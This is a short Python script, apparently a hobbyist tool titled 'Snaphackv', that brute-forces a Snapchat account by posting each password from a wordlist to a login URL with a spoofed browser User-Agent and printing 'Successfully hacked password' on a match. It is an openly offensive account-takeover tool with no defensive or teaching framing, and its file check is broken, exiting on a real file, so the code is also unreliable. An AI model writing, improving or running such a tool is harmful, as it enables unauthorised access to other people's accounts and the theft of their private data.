import requests
import time
import os
import pyfiglet

text =pyfiglet.figlet_format("Snaphackv")
print (text) 
#Coded By Arshdeep


# Snapchat login endpoint
login_url = input("Enter Snapchat URL: ")

# User-provided username
username = input("Enter Snapchat username: ")


filename = input("Password file Name: ")

if not os.path.exists(filename):
    print("File Not Found")
    exit()

if not os.path.isdir(filename):
    print("This is not File its a Folder")
    exit()

with open(filename, "r" , encoding="utf-8") as file:
    passwords = [line.strip() for line in file if line.strip()]

print(f"✅ {len(passwords)} File successfully load")

#passwords list from a file (one password per line)
#with open("passwords.txt", "r") as file:
    #passwords = [line.strip() for line in file]

# Headers to mimic a browser request
headers = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Safari/537.36",
    "Content-Type": "application/json"
}

# Loop through each password
for password in passwords:
    # Prepare the payload
    payload = {
        "username": username,
        "password": password
    }

    # Send POST request
    response = requests.post(login_url, json=payload, headers=headers)

    # Check if login was successful
    if response.status_code == 200 and "logged_in_user" in response.text:
        print(f" Successfully hacked password: {password}")
        break
    else:
        print(f" Failed with password: {password}")
        time.sleep(0.1)  # Add a delay to avoid overwhelming the server
